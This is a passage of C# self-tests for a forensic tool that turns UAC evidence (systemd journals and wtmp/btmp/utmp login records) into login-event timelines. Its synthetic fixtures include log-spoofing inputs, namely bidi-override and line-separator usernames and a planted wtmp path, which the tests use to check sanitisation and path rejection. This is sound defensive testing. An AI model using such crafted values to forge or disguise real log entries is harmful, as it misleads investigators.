                    UacJournalReader.TestMaxItemResolutionsOverride = null;
                }

                var stableFixture = new List<SyntheticJournalWriter.EntrySpec>();
                for (int si = 0; si < 12; si++)
                    stableFixture.Add(MakeEntry((ulong)(si + 1), JournalUsec(2026, 4, 1, 0, si, 0),
                        "sshd", "1", "stable " + si.ToString(CultureInfo.InvariantCulture)));
                string stablePath = Path.Combine(Path.GetTempPath(), "jn_stable_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(stablePath, SyntheticJournalWriter.BuildRegular(stableFixture, stableFixture[11].RealtimeUsec));
                JournalReadResult stableLarge = UacJournalReader.Read(stablePath, null, 100);
                JournalReadResult stableSmall = UacJournalReader.Read(stablePath, null, 10);
                foreach (JournalParsedEntry small in stableSmall.Entries)
                {
                    bool matched = false;
                    foreach (JournalParsedEntry large in stableLarge.Entries)
                    {
                        if (large.Seqnum != small.Seqnum) continue;
                        if (large.EntryIndex != small.EntryIndex)
                            throw new InvalidOperationException("entry index drift seq=" + small.Seqnum.ToString(CultureInfo.InvariantCulture));
                        matched = true;
                        break;
                    }
                    if (!matched)
                        throw new InvalidOperationException("stable seq missing");
                }
                TryDeleteFile(stablePath);

                UacJournalEventDeriver.TestMaxJournalEventRowsOverride = 3;
                CaseData budgetCase = null;
                string budgetDir = null;
                try
                {
                    budgetDir = Path.Combine(Path.GetTempPath(), "jn_budget_" + Guid.NewGuid().ToString("N"));
                    Directory.CreateDirectory(Path.Combine(budgetDir, "[root]", "var", "log", "journal", "ab"));
                    File.WriteAllText(Path.Combine(budgetDir, "uac.log"),
                        "2026-06-01 00:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                        "2026-06-01 00:00:00 +0000 INF Hostname: BUDGET\r\n",
                        new UTF8Encoding(false));
                    var five = new List<SyntheticJournalWriter.EntrySpec>();
                    for (int i = 0; i < 5; i++)
                        five.Add(MakeEntry((ulong)(i + 1), JournalUsec(2026, 6, 2, 10, i, 0), "sshd", "1",
                            "Accepted password for u" + i.ToString(CultureInfo.InvariantCulture) + " from 203.0.113.1 port 22 ssh2"));
                    File.WriteAllBytes(Path.Combine(budgetDir, "[root]", "var", "log", "journal", "ab", "system.journal"),
                        SyntheticJournalWriter.BuildRegular(five, five[4].RealtimeUsec));
                    budgetCase = CaseManager.LoadCaseFromFolder(budgetDir);
                    string budgetCsv = CaseManager.ResolveArtifactPath(budgetCase, ArtifactNames.UacJournalEventsCsv);
                    if (CountCsvDataRows(budgetCsv) != 3)
                        return false;
                    if (budgetCase.LoadWarnings == null || !budgetCase.LoadWarnings.Any(w => w.IndexOf("capped", StringComparison.OrdinalIgnoreCase) >= 0))
                        throw new InvalidOperationException("budget cap warning missing");
                }
                finally
                {
                    try { if (budgetCase != null) CaseManager.RemoveCase(budgetCase); } catch { }
                    if (!string.IsNullOrEmpty(budgetDir)) TryDeleteDir(budgetDir);
                    UacJournalEventDeriver.TestMaxJournalEventRowsOverride = null;
                }

                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("journal edge cases: " + (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteFile(tempFile);
                TryDeleteFile(compressedPath);
                TryDeleteFile(badFlagPath);
                TryDeleteFile(arenaPath);
                TryDeleteFile(onlinePath);
                TryDeleteFile(cyclePath);
            }
        }

        private static void TryDeleteFile(string path)
        {
            try { if (!string.IsNullOrEmpty(path) && File.Exists(path)) File.Delete(path); }
            catch { }
        }

        private static bool AnalyzeFolder_uac_login_outputs_derive_facts_without_inventing_utc()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_login_" + Guid.NewGuid().ToString("N"));
            try
            {
                string liveSystemDir = Path.Combine(dir, "live_response", "system");
                Directory.CreateDirectory(liveSystemDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-27 19:30:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Hostname: UAC-LOGIN-01\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(liveSystemDir, "last_-a_-F.txt"),
                    "alice pts/0 Mon Jul 27 17:10:11 2026 - Mon Jul 27 18:11:12 2026 (01:01) 203.0.113.8\r\n" +
                    "reboot system boot 6.8.0-test Mon Jul 27 16:00:00 2026 - Mon Jul 27 19:00:00 2026 (03:00)\r\n" +
                    "wtmp begins Mon Jul 27 16:00:00 2026\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(liveSystemDir, "lastb_-a_-F.txt"),
                    "root ssh:notty Mon Jul 27 17:05:00 2026 - Mon Jul 27 17:05:01 2026 (00:00) 198.51.100.20\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(liveSystemDir, "lastlog.txt"),
                    "Username         Port     From             Latest\r\n" +
                    "alice            pts/0    203.0.113.8      Mon Jul 27 09:10:11 +0000 2026\r\n" +
                    "nobody                                     **Never logged in**\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(liveSystemDir, "utmpdump_[root]var_log_wtmp.txt"),
                    "[7] [01234] [ts/0] [alice] [pts/0] [vpn.example] [203.0.113.8] [2026-07-27T09:10:11,123456+00:00]\r\n" +
                    "[8] [01234] [ts/0] [] [pts/0] [] [0.0.0.0] [2026-07-27T10:11:12,654321+00:00]\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(liveSystemDir, "utmpdump_corrupt.txt"),
                    "[7] [not-a-complete-record]\r\n",
                    new UTF8Encoding(false));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC login evidence was not detected.");

                string csvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacLoginEventsCsv);
                if (!File.Exists(csvPath))
                    throw new InvalidOperationException("UAC login canonical CSV was not created.");
                string csv = File.ReadAllText(csvPath);
                if (csv.IndexOf("LoginSessionObserved", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("LoginFailureObserved", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("LoginSessionStarted", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("LoginSessionEnded", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("2026-07-27T09:10:11.1234560Z", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("local-time-no-offset", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Login records were not derived as expected: " + csv);

                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(csvPath);
                Dictionary<string, string> localLast = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "last", StringComparison.Ordinal) &&
                    string.Equals(CorrelationCsvHelper.Get(x, "User"), "alice", StringComparison.Ordinal));
                if (localLast == null ||
                    !string.IsNullOrEmpty(CorrelationCsvHelper.Get(localLast, "TimeUtc")) ||
                    !string.Equals(CorrelationCsvHelper.Get(localLast, "TimeParseStatus"),
                        "local-time-no-offset", StringComparison.Ordinal))
                    throw new InvalidOperationException("Local last timestamp was incorrectly promoted to UTC.");

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                string[] evidenceRows = evidenceIndex.Split(new string[] { "\r\n", "\n" },
                    StringSplitOptions.RemoveEmptyEntries);
                string validUtmp = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("utmpdump_[root]var_log_wtmp.txt", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(validUtmp) ||
                    validUtmp.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Valid utmpdump source was not marked normalized-source.");
                string corruptUtmp = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("utmpdump_corrupt.txt", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(corruptUtmp) ||
                    corruptUtmp.IndexOf("\"indexed-raw\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Corrupt utmpdump source was not retained as indexed-raw.");

                FactStore store = FactStore.BuildFromCase(c);
                Fact started = store.Facts.FirstOrDefault(x =>
                    x.Source == UacLoginEventNormalizer.SourceName &&
                    string.Equals(x.Action, "LoginSessionStarted", StringComparison.Ordinal) &&
                    HasEntity(x, "User", "alice") &&
                    HasEntity(x, "RemoteIP", "203.0.113.8"));
                if (started == null || started.Time.Year != 2026 ||
                    !HasEntity(started, "SessionRecordId", "ts/0"))
                    throw new InvalidOperationException("Offset-backed login fact was not normalized.");

                Fact local = store.Facts.FirstOrDefault(x =>
                    x.Source == UacLoginEventNormalizer.SourceName &&
                    string.Equals(x.Action, "LoginSessionObserved", StringComparison.Ordinal) &&
                    HasEntity(x, "User", "alice"));
                if (local == null || local.Time != DateTime.MinValue || !local.FallbackUsed ||
                    local.ParserNote.IndexOf("no UTC value was invented", StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("Local-time provenance guard was not preserved.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC login integration test failed: " + (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_binary_wtmp_btmp_utmp_login_sources()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_binlogin_" + Guid.NewGuid().ToString("N"));
            try
            {
                string liveSystemDir = Path.Combine(dir, "live_response", "system");
                Directory.CreateDirectory(liveSystemDir);
                string wtmpPathBracket = Path.Combine(dir, "[root]", "var", "log");
                string wtmpPathRoot = Path.Combine(dir, "root", "var", "log");
                string btmpPath = Path.Combine(dir, "[root]", "var", "log");
                string utmpPath = Path.Combine(dir, "[root]", "run");
                Directory.CreateDirectory(wtmpPathBracket);
                Directory.CreateDirectory(wtmpPathRoot);
                Directory.CreateDirectory(btmpPath);
                Directory.CreateDirectory(utmpPath);

                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-27 19:30:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Hostname: UAC-BINLOGIN-01\r\n",
                    new UTF8Encoding(false));

                long tvUser = UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 9, 10, 11, DateTimeKind.Utc));
                long tvBoot = UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 16, 0, 0, DateTimeKind.Utc));
                long tvDead = UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 10, 11, 12, DateTimeKind.Utc));
                long tvFail = UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 17, 5, 0, DateTimeKind.Utc));

                byte[] wtmpRecords = new byte[0];
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 1234, "pts/0", "ts/0", "alice", "vpn.example",
                    tvUser, 123456, UacSelfTestIpv4Words("203.0.113.8"), 0, 0, 7));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 2345, "pts/1", "ts/1", "bob", "peer.example",
                    tvUser, 0, UacSelfTestIpv6Words("2001:db8::abcd"), 0, 0, 8));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    8, 1234, "pts/0", "ts/0", "", "", tvDead, 654321, new int[4], 1, 0, 7));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    2, 0, "~", "~~", "reboot", "6.1.0", tvBoot, 0, new int[4], 0, 0, 0));
                byte[] partialWtmp = UacSelfTestConcat(wtmpRecords, new byte[] { 1, 2, 3 });
                File.WriteAllBytes(Path.Combine(wtmpPathRoot, "wtmp.1"), partialWtmp);
                long tvOld = UacSelfTestUnixSeconds(new DateTime(1980, 6, 1, 0, 0, 0, DateTimeKind.Utc));
                long tvFuture = UacSelfTestUnixSeconds(new DateTime(2035, 1, 2, 3, 4, 5, DateTimeKind.Utc));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 1, "pts/8", "t8", "clock-old", "h1", tvOld, 0, new int[4], 0, 0, 1));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 2, "pts/9", "t9", "clock-future", "h2", tvFuture, 0, new int[4], 0, 0, 2));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 3, "pts/7", "t7", "clock-negative", "h3", -1, 0, new int[4], 0, 0, 3));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 4, "pts/6", "t6", Encoding.UTF8.GetBytes("tag\U000E0001x"), "h4", tvUser, 0, new int[4], 0, 0, 4));
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 5, "pts/5", "t5", Encoding.UTF8.GetBytes("ok\U0001F600"), "h5", tvUser, 0, new int[4], 0, 0, 5));
                byte[] bidiUser = Encoding.UTF8.GetBytes("adm\u202Enimda");
                wtmpRecords = UacSelfTestConcat(wtmpRecords, UacSelfTestBuildLinuxUtmpRecord(
                    7, 77, "pts/3", "bd/0", bidiUser, "host\u2028evil", tvUser, 0, new int[4], 0, 0, 3));
                File.WriteAllBytes(Path.Combine(wtmpPathBracket, "wtmp"), wtmpRecords);
                string apache2Dir = Path.Combine(wtmpPathBracket, "apache2");
                Directory.CreateDirectory(apache2Dir);
                File.WriteAllBytes(Path.Combine(apache2Dir, "wtmp"),
                    UacSelfTestBuildLinuxUtmpRecord(7, 666, "pts/0", "xx", "PLANTED", "bad", tvUser, 0, new int[4], 0, 0, 1));
                if (BitConverter.ToInt16(wtmpRecords, 0) != 7 ||
                    Encoding.UTF8.GetString(wtmpRecords, 44, 32).TrimEnd('\0') != "alice" ||
                    BitConverter.ToInt32(wtmpRecords, 344) != 123456)
                    throw new InvalidOperationException("Fixture wtmp record 0 was not built as expected.");
                byte[] wtmpOnDisk = File.ReadAllBytes(Path.Combine(wtmpPathBracket, "wtmp"));
                if (wtmpOnDisk.Length != wtmpRecords.Length ||
                    BitConverter.ToInt16(wtmpOnDisk, 0) != 7)
                    throw new InvalidOperationException("Fixture wtmp file on disk did not match builder.");

                byte[] btmpRecord = UacSelfTestBuildLinuxUtmpRecord(
                    7, 9999, "ssh:notty", "ts/9", "root", "attacker.example",
                    tvFail, 0, UacSelfTestIpv4Words("198.51.100.20"), 0, 0, 9);
                File.WriteAllBytes(Path.Combine(btmpPath, "btmp"), btmpRecord);
                File.WriteAllText(Path.Combine(liveSystemDir, "lastb_-a_-F.txt"),
                    "root ssh:notty Mon Jul 27 17:05:00 2026 - Mon Jul 27 17:05:01 2026 (00:00) 198.51.100.20\r\n",
                    new UTF8Encoding(false));

                byte[] controlUser = new byte[32];
                controlUser[0] = (byte)'a';
                controlUser[1] = 0x07;
                controlUser[2] = (byte)'b';
                for (int i = 3; i < 32; i++)
                    controlUser[i] = (byte)('c' + (i % 10));
                byte[] utmpRecord = UacSelfTestBuildLinuxUtmpRecord(
                    7, 555, "pts/2", "ts/2", controlUser, "desk", tvUser, 0,
                    UacSelfTestIpv4Words("10.0.0.5"), 0, 0, 3);
                File.WriteAllBytes(Path.Combine(utmpPath, "utmp"), utmpRecord);

                File.WriteAllText(Path.Combine(wtmpPathBracket, "wtmp.1.gz"), "not-a-binary-wtmp", new UTF8Encoding(false));

                File.WriteAllBytes(Path.Combine(wtmpPathRoot, "wtmp"), Enumerable.Repeat((byte)0xFF, UtmpRecordSizeForSelfTest).ToArray());

                if (UacLoginEventDeriver.IsSupportedSourceRelativePath("[root]/var/log/wtmp.1.gz"))
                    throw new InvalidOperationException("Compressed wtmp rotation was incorrectly supported.");
                if (!UacLoginEventDeriver.IsSupportedSourceRelativePath("root/var/log/wtmp") ||
                    !UacLoginEventDeriver.IsSupportedSourceRelativePath("[root]/var/log/btmp") ||
                    !UacLoginEventDeriver.IsSupportedSourceRelativePath("[root]/run/utmp"))
                    throw new InvalidOperationException("Binary login source paths were not recognized.");
                if (UacLoginEventDeriver.IsSupportedSourceRelativePath("[root]/var/log/apache2/wtmp") ||
                    UacLoginEventDeriver.IsSupportedSourceRelativePath("[root]/run/app/utmp") ||
                    UacLoginEventDeriver.IsSupportedSourceRelativePath("x/y/[root]/var/log/wtmp") ||
                    UacLoginEventDeriver.IsSupportedSourceRelativePath("[root]/home/u/root/var/log/wtmp"))
                    throw new InvalidOperationException("Non-canonical binary login paths were incorrectly accepted.");

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC binary login evidence was not detected.");

                string csvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacLoginEventsCsv);
                if (!File.Exists(csvPath))
                    throw new InvalidOperationException("UAC login canonical CSV was not created for binary sources.");
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(csvPath);

                Dictionary<string, string> ipv4 = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "wtmp-binary", StringComparison.Ordinal) &&
                    string.Equals(CorrelationCsvHelper.Get(x, "User"), "alice", StringComparison.Ordinal) &&
                    string.Equals(CorrelationCsvHelper.Get(x, "TimeUtc"), "2026-07-27T09:10:11.1234560Z", StringComparison.Ordinal) &&
                    string.Equals(CorrelationCsvHelper.Get(x, "RemoteAddress"), "203.0.113.8", StringComparison.Ordinal));
                if (ipv4 == null ||
                    !string.Equals(CorrelationCsvHelper.Get(ipv4, "TimeParseStatus"), "epoch-utc", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(ipv4, "Action"), "LoginSessionStarted", StringComparison.Ordinal))
                    throw new InvalidOperationException("IPv4 wtmp-binary row was not derived as expected.");
                if (rows.FirstOrDefault(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "SourcePath"), "[root]/var/log/wtmp", StringComparison.OrdinalIgnoreCase) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "User"), "alice", StringComparison.Ordinal)) == null)
                    throw new InvalidOperationException("[root]/var/log/wtmp did not produce the alice wtmp-binary row.");

                if (rows.FirstOrDefault(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "wtmp-binary", StringComparison.Ordinal) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "User"), "bob", StringComparison.Ordinal) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "RemoteAddress"), "2001:db8::abcd", StringComparison.Ordinal)) == null)
                    throw new InvalidOperationException("IPv6 wtmp-binary row was not derived.");

                if (rows.FirstOrDefault(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "Action"), "SystemBootObserved", StringComparison.Ordinal) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "wtmp-binary", StringComparison.Ordinal)) == null)
                    throw new InvalidOperationException("BOOT_TIME wtmp-binary row was not derived.");
                if (rows.Any(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "Action"), "SystemBootObserved", StringComparison.Ordinal) &&
                        (!string.IsNullOrEmpty(CorrelationCsvHelper.Get(x, "RemoteAddress")) ||
                         !string.IsNullOrEmpty(CorrelationCsvHelper.Get(x, "RemoteHost")) ||
                         (CorrelationCsvHelper.Get(x, "Details") ?? "").IndexOf("kernel=6.1.0", StringComparison.Ordinal) < 0)))
                    throw new InvalidOperationException("BOOT_TIME kernel version was reported as a remote host.");

                Dictionary<string, string> fail = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "btmp-binary", StringComparison.Ordinal));
                if (fail == null ||
                    !string.Equals(CorrelationCsvHelper.Get(fail, "Action"), "LoginFailureObserved", StringComparison.Ordinal))
                    throw new InvalidOperationException("btmp-binary row did not use failed-login action.");
                if (rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "lastb", StringComparison.Ordinal)))
                    throw new InvalidOperationException("lastb text was not skipped when btmp-binary rows were present.");

                string ctrl = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "utmp-binary", StringComparison.Ordinal)) != null
                    ? CorrelationCsvHelper.Get(rows.First(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "utmp-binary", StringComparison.Ordinal)), "User")
                    : null;
                if (string.IsNullOrEmpty(ctrl) || ctrl.IndexOf('\uFFFD') < 0 || ctrl.Length != 32)
                    throw new InvalidOperationException("utmp-binary user field was not sanitized as expected.");

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                if (evidenceIndex.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0 ||
                    evidenceIndex.IndexOf("[root]/var/log/wtmp", StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("Binary wtmp source was not marked normalized-source.");
                if (evidenceIndex.IndexOf("root/var/log/wtmp", StringComparison.OrdinalIgnoreCase) < 0 ||
                    evidenceIndex.IndexOf("\"indexed-raw\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Rejected text wtmp source was not retained as indexed-raw.");
                if (rows.Any(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "SourcePath"), "root/var/log/wtmp", StringComparison.OrdinalIgnoreCase)))
                    throw new InvalidOperationException("Rejected text wtmp source produced login rows.");

                bool warnedTrailing = c.LoadWarnings != null && c.LoadWarnings.Any(x =>
                    x.IndexOf("trailing bytes", StringComparison.OrdinalIgnoreCase) >= 0);
                bool warnedReject = c.LoadWarnings != null && c.LoadWarnings.Any(x =>
                    x.IndexOf("not a supported glibc utmp", StringComparison.OrdinalIgnoreCase) >= 0);
                if (!warnedTrailing || !warnedReject)
                    throw new InvalidOperationException("Expected binary login derive warnings were not recorded.");
                if (rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "PLANTED", StringComparison.Ordinal)) ||
                    rows.Any(x => (CorrelationCsvHelper.Get(x, "SourcePath") ?? "").IndexOf("apache2", StringComparison.OrdinalIgnoreCase) >= 0))
                    throw new InvalidOperationException("Planted non-canonical wtmp path produced login rows.");
                if (rows.FirstOrDefault(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "User"), "clock-old", StringComparison.Ordinal) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "TimeParseStatus"), "epoch-utc-implausible", StringComparison.Ordinal)) == null ||
                    rows.FirstOrDefault(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "User"), "clock-future", StringComparison.Ordinal) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "TimeParseStatus"), "epoch-utc-implausible", StringComparison.Ordinal)) == null)
                    throw new InvalidOperationException("Implausible epoch timestamps were not preserved.");
                if (rows.FirstOrDefault(x =>
                        string.Equals(CorrelationCsvHelper.Get(x, "User"), "clock-negative", StringComparison.Ordinal) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "TimeParseStatus"), "epoch-utc-implausible", StringComparison.Ordinal) &&
                        (CorrelationCsvHelper.Get(x, "TimeUtc") ?? "").StartsWith("1969-12-31T23:59:59", StringComparison.Ordinal)) == null)
                    throw new InvalidOperationException("A negative tv_sec record was not kept as epoch-utc-implausible.");
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "tag\uFFFDx", StringComparison.Ordinal)))
                    throw new InvalidOperationException("Supplementary format character U+E0001 was not replaced.");
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "ok\U0001F600", StringComparison.Ordinal)))
                    throw new InvalidOperationException("An ordinary supplementary character was altered.");
                Dictionary<string, string> bidiRow = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Terminal"), "pts/3", StringComparison.Ordinal) &&
                    CorrelationCsvHelper.Get(x, "User").IndexOf("adm", StringComparison.Ordinal) >= 0);
                if (bidiRow == null ||
                    CorrelationCsvHelper.Get(bidiRow, "User").IndexOf('\uFFFD') < 0 ||
                    CorrelationCsvHelper.Get(bidiRow, "User").IndexOf('\u202E') >= 0 ||
                    (CorrelationCsvHelper.Get(bidiRow, "RemoteHost") ?? "").IndexOf('\u2028') >= 0)
                    throw new InvalidOperationException("Bidirectional/format separator characters were not sanitized.");

                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC binary login integration test failed: " + (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_binary_login_path_and_precedence_hardening()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_binprec_" + Guid.NewGuid().ToString("N"));
            try
            {
                string liveSystemDir = Path.Combine(dir, "live_response", "system");
                Directory.CreateDirectory(liveSystemDir);
                string logDir = Path.Combine(dir, "[root]", "var", "log");
                string runDir = Path.Combine(dir, "[root]", "run");
                Directory.CreateDirectory(logDir);
                Directory.CreateDirectory(runDir);

                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-27 19:30:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Operating system: linux\r\n",
                    new UTF8Encoding(false));

                long tv = UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 10, 0, 0, DateTimeKind.Utc));
                byte[] rotationOnly = UacSelfTestBuildLinuxUtmpRecord(
                    7, 1, "pts/0", "r0", "rot-only", "host", tv, 0, new int[4], 0, 0, 1);
                File.WriteAllBytes(Path.Combine(logDir, "wtmp.1"), rotationOnly);
                File.WriteAllText(Path.Combine(liveSystemDir, "last.txt"),
                    "charlie pts/1 Mon Jul 27 18:00:00 2026 - still logged in\r\n",
                    new UTF8Encoding(false));

                byte[] utmpRecord = UacSelfTestBuildLinuxUtmpRecord(
                    7, 42, "pts/4", "s4", "dana", "desk", tv, 0,
                    UacSelfTestIpv4Words("10.1.1.4"), 0, 0, 4);
                File.WriteAllBytes(Path.Combine(runDir, "utmp"), utmpRecord);
                File.WriteAllText(Path.Combine(liveSystemDir, "utmpdump_[root]run_utmp.txt"),
                    "[7] [42] [s4] [dana] [pts/4] [] [10.1.1.4] [2026-07-27T10:00:00,000000+00:00]\r\n",
                    new UTF8Encoding(false));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                List<Dictionary<string, string>> rows = CorrelationCsvHelper.ReadCsv(
                    CaseManager.ResolveArtifactPath(c, ArtifactNames.UacLoginEventsCsv));
                if (!rows.Any(x => string.Equals(CorrelationCsvHelper.Get(x, "SourceType"), "last", StringComparison.Ordinal) &&
                        string.Equals(CorrelationCsvHelper.Get(x, "User"), "charlie", StringComparison.Ordinal)))
                    throw new InvalidOperationException("last.txt was suppressed when only a wtmp rotation produced binary rows.");
                if (rows.Count(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "dana", StringComparison.Ordinal)) != 1)
                    throw new InvalidOperationException("utmp and utmpdump both emitted session rows for dana.");

                // The same collection under one wrapper folder still pairs the dump with its binary.
                string wrapped = Path.Combine(Path.GetTempPath(), "ircol_uac_binwrap_" + Guid.NewGuid().ToString("N"));
                try
                {
                    string inner = Path.Combine(wrapped, "uac-host-linux");
                    Directory.CreateDirectory(Path.Combine(inner, "live_response", "system"));
                    Directory.CreateDirectory(Path.Combine(inner, "[root]", "run"));
                    File.Copy(Path.Combine(dir, "uac.log"), Path.Combine(inner, "uac.log"));
                    File.WriteAllBytes(Path.Combine(inner, "[root]", "run", "utmp"), utmpRecord);
                    File.Copy(Path.Combine(liveSystemDir, "utmpdump_[root]run_utmp.txt"),
                        Path.Combine(inner, "live_response", "system", "utmpdump_[root]run_utmp.txt"));
                    CaseData wc = CaseManager.LoadCaseFromFolder(wrapped);
                    List<Dictionary<string, string>> wrows = CorrelationCsvHelper.ReadCsv(
                        CaseManager.ResolveArtifactPath(wc, ArtifactNames.UacLoginEventsCsv));
                    if (wrows.Count(x => string.Equals(CorrelationCsvHelper.Get(x, "User"), "dana", StringComparison.Ordinal)) != 1)
                        throw new InvalidOperationException("Wrapper folder: utmp and utmpdump both emitted session rows for dana.");
                }
                finally
                {
                    TryDeleteDir(wrapped);
                }
                return true;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_binary_login_coverage_scope_and_rotation_rank()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_binscope_" + Guid.NewGuid().ToString("N"));
            int? prevRows = UacLoginEventDeriver.TestMaxBinaryRowsPerKindOverride;
            try
            {
                string uacLog = "2026-07-27 19:30:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 19:30:00 +0000 INF Operating system: linux\r\n";
                long tv = UacSelfTestUnixSeconds(new DateTime(2026, 7, 27, 10, 0, 0, DateTimeKind.Utc));

                // Host A: a fully parsed utmp. Host B: only a utmpdump of its utmp.
                foreach (string host in new string[] { "hostA", "hostB" })
                {
                    string inner = Path.Combine(dir, host);
                    Directory.CreateDirectory(Path.Combine(inner, "live_response", "system"));
                    File.WriteAllText(Path.Combine(inner, "uac.log"), uacLog, new UTF8Encoding(false));
                }
                Directory.CreateDirectory(Path.Combine(dir, "hostA", "[root]", "run"));
                File.WriteAllBytes(Path.Combine(dir, "hostA", "[root]", "run", "utmp"),
                    UacSelfTestBuildLinuxUtmpRecord(7, 1, "pts/1", "s1", "alpha", "a", tv, 0, new int[4], 0, 0, 1));
